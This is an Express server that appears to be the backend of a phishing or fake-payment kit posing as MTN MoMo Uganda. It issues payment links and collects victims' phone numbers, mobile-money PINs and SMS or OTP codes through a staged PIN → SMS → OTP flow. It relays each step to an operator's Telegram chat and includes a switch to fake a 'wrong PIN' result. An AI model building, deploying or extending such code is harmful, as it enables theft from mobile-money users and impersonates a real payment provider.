'use strict';

const express = require('express');
const path = require('path');
const crypto = require('crypto');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 5000;
const SIMULATE_WRONG_PIN = process.env.MTN_SIMULATE_WRONG_PIN === '1';

/* ============================================================
   Telegram configuration
   ============================================================ */

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';
const TELEGRAM_DISABLED  = process.env.TELEGRAM_DISABLED === '1' ||
                           !TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID;

function escHtml(s) {
  return String(s == null ? '' : s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

async function sendTelegramMessage(text) {
  if (TELEGRAM_DISABLED) {
    if (process.env.TELEGRAM_DEBUG === '1') {
      console.log('[Telegram:disabled]', text.replace(/\n/g, ' | '));
    }
    return;
  }
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true
        })
      }
    );
    if (!res.ok) {
      const err = await res.text();
      console.error('[Telegram] Send failed:', res.status, err);
    }
  } catch (e) {
    console.error('[Telegram] Network error:', e.message);
  }
}

/* ============================================================
   App setup
   ============================================================ */

app.use(express.json({ limit: '256kb' }));

app.use(express.static(path.join(__dirname, 'public'), {
  extensions: ['html'],
  index: 'admin.html'
}));

/* ============================================================
   In-memory store
   ============================================================ */

const links = new Map();
const flow  = new Map();

const CODE_CHARS = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';

function genCode(len = 9) {
  let out = '';
  for (let i = 0; i < len; i++) out += CODE_CHARS[crypto.randomInt(CODE_CHARS.length)];
  return out;
}

function genOtp() {
  return String(crypto.randomInt(1000, 10000));
}

function now() { return Date.now(); }

function isExpired(link) {
  return !!(link && link.expiresAt && now() > link.expiresAt);
}

function shapeForClient(p) {
  return {
    ok: true,
    trackingNumber:  p.trackingNumber,
    accountName:     p.accountName,
    accountNumber:   p.accountNumber,
    modeOfPayment:   p.modeOfPayment,
    marketedBy:      p.marketedBy,
    receiptOptional: p.receiptOptional,
    purpose:         p.purpose,
    amount:          p.amount,
    currency:        p.currency,
    countryName:     p.countryName,
    lang:            p.lang,
    createdAt:       p.createdAt,
    timestamp:       p.timestamp,
    expiresAt:       p.expiresAt,
    expiryHours:     p.expiryHours,
    isAccepted:      !!p.isAccepted,
    isDeclined:      !!p.isDeclined,
    am:  p.amount,
    cur: p.currency,
    rn:  p.accountName,
    an:  p.accountNumber,
    pm:  p.modeOfPayment,
    mk:  p.marketedBy,
    sn:  p.receiptOptional,
    pu:  p.purpose,
    c:   p.countryName,
    dt:  p.createdAt
  };
}

function getFlow(ref) {
  let f = flow.get(ref);
  if (!f) {
    f = {
      stage: 'pin',
      decision: 'pending',
      otp: null,
      createdAt: now(),
      lastActivityAt: now()
    };
    flow.set(ref, f);
  }
  return f;
}

function requireLiveLink(ref, res) {
  const p = links.get(ref);
  if (!p) { res.status(404).json({ ok: false, error: 'Link not found' }); return null; }
  if (p.isDeclined) { res.status(409).json({ ok: false, error: 'Link declined' }); return null; }
  if (isExpired(p)) { res.status(410).json({ ok: false, error: 'Link expired' }); return null; }
  return p;
}

/* ============================================================
   Healthcheck for Railway
   ============================================================ */

app.get('/health', (req, res) => {
  res.json({ ok: true, uptime: process.uptime() });
});

/* ============================================================
   Debug: what does the container filesystem look like?
   Remove this route before going live.
   ============================================================ */

app.get('/_files', (req, res) => {
  const dir = path.join(__dirname, 'public');
  let files = [];
  let err = null;
  try { files = fs.readdirSync(dir); } catch (e) { err = e.message; }
  res.json({
    dirname: __dirname,
    publicDir: dir,
    publicExists: fs.existsSync(dir),
    error: err,
    files
  });
});

/* ============================================================
   POST /api/links
   ============================================================ */

app.post('/api/links', (req, res) => {
  const b = req.body || {};
  if (!b.accountName || !b.accountNumber || !b.amount) {
    return res.status(400).json({ ok: false, error: 'Missing accountName / accountNumber / amount' });
  }
  const code = (b.trackingNumber && String(b.trackingNumber).trim().toUpperCase()) || genCode();
  if (links.has(code)) {
    return res.status(409).json({ ok: false, error: 'Reference already exists' });
  }
  const expiryHours = Math.max(1, Math.min(24, parseInt(b.expiryHours, 10) || 6));
  const expiresAt = now() + expiryHours * 60 * 60 * 1000;

  const record = {
    trackingNumber:  code,
    accountName:     String(b.accountName).trim(),
    accountNumber:   String(b.accountNumber).trim(),
    modeOfPayment:   String(b.modeOfPayment || 'MTN MoMo').trim(),
    marketedBy:      String(b.marketedBy || '').trim(),
    receiptOptional: String(b.receiptOptional || '').trim(),
    purpose:         String(b.purpose || '').trim(),
    amount:          Number(b.amount).toFixed(2),
    currency:        'UGX',
    countryName:     'Uganda',
    lang:            (b.lang === 'fr') ? 'fr' : 'en',
    createdAt:       new Date().toISOString(),
    timestamp:       b.timestamp || '',
    expiresAt,
    expiryHours,
    isAccepted:      false,
    isDeclined:      false
  };
  links.set(code, record);
  getFlow(code);

  sendTelegramMessage(
    `🆕 <b>New payment link</b>\n` +
    `Ref: <code>${escHtml(code)}</code>\n` +
    `Amount: <b>UGX ${escHtml(record.amount)}</b>\n` +
    `To: ${escHtml(record.accountName)} · ${escHtml(record.accountNumber)}\n` +
    `Purpose: ${escHtml(record.purpose || '—')}\n` +
    `Expires in: ${escHtml(record.expiryHours)}h`
  );

  return res.json({ ok: true, code, expiresAt });
});

/* ============================================================
   GET /api/links/:code
   ============================================================ */

app.get('/api/links/:code', (req, res) => {
  const p = links.get(req.params.code);
  if (!p) return res.status(404).json({ ok: false, error: 'Not found' });
  return res.json(shapeForClient(p));
});

/* ============================================================
   Legacy direct-confirm endpoints
   ============================================================ */

app.post('/api/links/:code/confirm', (req, res) => {
  const p = links.get(req.params.code);
  if (!p) return res.status(404).json({ ok: false, error: 'Not found' });
  if (p.isDeclined) return res.status(409).json({ ok: false, error: 'Already declined' });
  if (isExpired(p)) return res.status(410).json({ ok: false, error: 'Expired' });

  const { phone, pin } = req.body || {};
  const digits = String(phone || '').replace(/\D/g, '');
  const okPhone =
    /^256[37]\d{8}$/.test(digits) ||
    /^0[37]\d{8}$/.test(digits) ||
    /^[37]\d{8}$/.test(digits);
  if (!okPhone) return res.status(400).json({ ok: false, error: 'Invalid Uganda phone number' });
  if (!pin || !/^\d{4}$/.test(String(pin))) return res.status(400).json({ ok: false, error: 'Invalid PIN' });

  p.isAccepted = true;
  p.confirmedAt = new Date().toISOString();

  sendTelegramMessage(
    `✅ <b>Payment confirmed (direct)</b>\n` +
    `Ref: <code>${escHtml(p.trackingNumber)}</code>\n` +
    `Amount: <b>UGX ${escHtml(p.amount)}</b>\n` +
    `To: ${escHtml(p.accountName)}\n` +
    `Phone: ${escHtml(phone)}`
  );

  return res.json({ ok: true, trackingNumber: p.trackingNumber });
});

app.post('/api/links/:code/decline', (req, res) => {
  const p = links.get(req.params.code);
  if (!p) return res.status(404).json({ ok: false, error: 'Not found' });
  p.isDeclined = true;

  sendTelegramMessage(
    `❌ <b>Payment declined</b>\n` +
    `Ref: <code>${escHtml(p.trackingNumber)}</code>\n` +
    `Amount: UGX ${escHtml(p.amount)}\n` +
    `To: ${escHtml(p.accountName)}`
  );

  return res.json({ ok: true });
});

/* ============================================================
   /api/mtn/* — PIN → SMS → OTP
   ============================================================ */

app.post('/api/mtn/pin', (req, res) => {
  const { tx, pin, phone, lang } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  const p = requireLiveLink(tx, res);
  if (!p) return;
  if (!pin || !/^\d{4,6}$/.test(String(pin))) {
    return res.status(400).json({ ok: false, error: 'Invalid PIN' });
  }
  const f = getFlow(tx);
  f.stage = 'sms';
  f.decision = 'pending';
  f.lastActivityAt = now();

  if (SIMULATE_WRONG_PIN && String(pin).endsWith('0')) {
    f.decision = 'wrong_pin';
    sendTelegramMessage(
      `⚠️ <b>Wrong PIN entered</b>\n` +
      `Ref: <code>${escHtml(tx)}</code>\n` +
      `Attempt from phone: ${escHtml(phone || '—')}\n` +
      `Lang: ${escHtml(lang || 'en')}`
    );
  } else {
    sendTelegramMessage(
      `🔓 <b>PIN accepted</b>\n` +
      `Ref: <code>${escHtml(tx)}</code>\n` +
      `Amount: UGX ${escHtml(p.amount)}\n` +
      `To: ${escHtml(p.accountName)}\n` +
      `Phone: ${escHtml(phone || '—')}`
    );
  }
  return res.json({ ok: true });
});

app.get('/api/mtn/status/:ref', (req, res) => {
  const p = links.get(req.params.ref);
  if (!p) return res.json({ decision: 'inactive' });
  if (p.isDeclined) return res.json({ decision: 'declined' });
  if (isExpired(p)) return res.json({ decision: 'expired' });
  const f = flow.get(req.params.ref);
  return res.json({ decision: f ? f.decision : 'inactive' });
});

app.post('/api/mtn/sms', (req, res) => {
  const { tx, code, message } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  const p = requireLiveLink(tx, res);
  if (!p) return;
  if (!code || String(code).length < 4) {
    return res.status(400).json({ ok: false, error: 'Invalid code' });
  }
  const f = getFlow(tx);
  f.stage = 'otp';
  f.decision = 'pending';
  f.lastActivityAt = now();

  if (!f.otp) {
    f.otp = genOtp();
    console.log(`[MTN] OTP for ${tx}: ${f.otp}`);
    sendTelegramMessage(
      `🔐 <b>MTN MoMo OTP</b>\n` +
      `Ref: <code>${escHtml(tx)}</code>\n` +
      `OTP: <b>${escHtml(f.otp)}</b>\n` +
      `Amount: UGX ${escHtml(p.amount)}\n` +
      `To: ${escHtml(p.accountName)}\n` +
      `Phone: ${escHtml(p.accountNumber)}\n` +
      `Message: <i>${escHtml(String(message || '').slice(0, 80))}</i>`
    );
  }
  return res.json({ ok: true });
});

app.get('/api/mtn/sms-status/:ref', (req, res) => {
  const p = links.get(req.params.ref);
  if (!p) return res.json({ decision: 'inactive' });
  if (p.isDeclined) return res.json({ decision: 'declined' });
  if (isExpired(p)) return res.json({ decision: 'expired' });
  const f = flow.get(req.params.ref);
  if (!f) return res.json({ decision: 'inactive' });
  if (f.decision === 'pending' && now() - f.lastActivityAt > 5 * 60 * 1000) {
    f.decision = 'expired';
  }
  return res.json({ decision: f.decision });
});

app.post('/api/mtn/otp', (req, res) => {
  const { tx, otp } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  const p = requireLiveLink(tx, res);
  if (!p) return;
  const f = getFlow(tx);
  if (!f.otp) return res.status(409).json({ ok: false, error: 'No OTP outstanding' });
  if (String(otp) !== String(f.otp)) {
    return res.status(400).json({ ok: false, error: 'Wrong OTP' });
  }
  f.decision = 'approved';
  f.stage = 'done';
  f.lastActivityAt = now();
  p.isAccepted = true;
  p.confirmedAt = new Date().toISOString();

  sendTelegramMessage(
    `✅ <b>Payment confirmed</b>\n` +
    `Ref: <code>${escHtml(tx)}</code>\n` +
    `Amount: <b>UGX ${escHtml(p.amount)}</b>\n` +
    `To: ${escHtml(p.accountName)} · ${escHtml(p.accountNumber)}\n` +
    `Sender: ${escHtml(p.marketedBy || 'MTN MoMo')}\n` +
    `Purpose: ${escHtml(p.purpose || '—')}`
  );

  return res.json({ ok: true });
});

app.get('/api/mtn/otp-status/:ref', (req, res) => {
  const p = links.get(req.params.ref);
  if (!p) return res.json({ decision: 'inactive' });
  if (p.isDeclined) return res.json({ decision: 'declined' });
  if (isExpired(p)) return res.json({ decision: 'expired' });
  const f = flow.get(req.params.ref);
  if (!f) return res.json({ decision: 'inactive' });
  if (f.decision === 'pending' && now() - f.lastActivityAt > 5 * 60 * 1000) {
    f.decision = 'expired';
  }
  return res.json({ decision: f.decision });
});

app.post('/api/mtn/resend', (req, res) => {
  const { tx, stage } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  if (stage !== 'sms' && stage !== 'otp') {
    return res.status(400).json({ ok: false, error: 'Invalid stage' });
  }
  const p = requireLiveLink(tx, res);
  if (!p) return;
  const f = getFlow(tx);
  f.lastActivityAt = now();
  if (stage === 'otp') {
    f.otp = genOtp();
    f.decision = 'pending';
    console.log(`[MTN] OTP resend for ${tx}: ${f.otp}`);
    sendTelegramMessage(
      `🔄 <b>OTP resent</b>\n` +
      `Ref: <code>${escHtml(tx)}</code>\n` +
      `New OTP: <b>${escHtml(f.otp)}</b>`
    );
  } else {
    f.decision = 'pending';
    sendTelegramMessage(
      `🔄 <b>SMS flow restarted</b>\n` +
      `Ref: <code>${escHtml(tx)}</code>`
    );
  }
  return res.json({ ok: true });
});

/* ============================================================
   Dev-only debug endpoint
   ============================================================ */

if (process.env.NODE_ENV !== 'production') {
  app.get('/api/_debug/:ref', (req, res) => {
    const f = flow.get(req.params.ref);
    const p = links.get(req.params.ref);
    res.json({ flow: f || null, link: p ? shapeForClient(p) : null });
  });
}

/* ============================================================
   Error handling + fallback
   ============================================================ */

app.use((err, req, res, next) => {
  console.error('[unhandled]', err);
  if (res.headersSent) return next(err);
  res.status(500).json({ ok: false, error: 'Server error' });
});

app.use((req, res) => {
  res.status(404).json({ ok: false, error: 'Not found' });
});

/* ============================================================
   Boot
   ============================================================ */

app.listen(PORT, () => {
  console.log(`MTN MoMo Uganda server listening on http://localhost:${PORT}`);
  if (TELEGRAM_DISABLED) {
    console.log('[Telegram] Notifications disabled (no token/chat ID, or TELEGRAM_DISABLED=1)');
  } else {
    console.log(`[Telegram] Notifications enabled → chat ${TELEGRAM_CHAT_ID}`);
  }
});
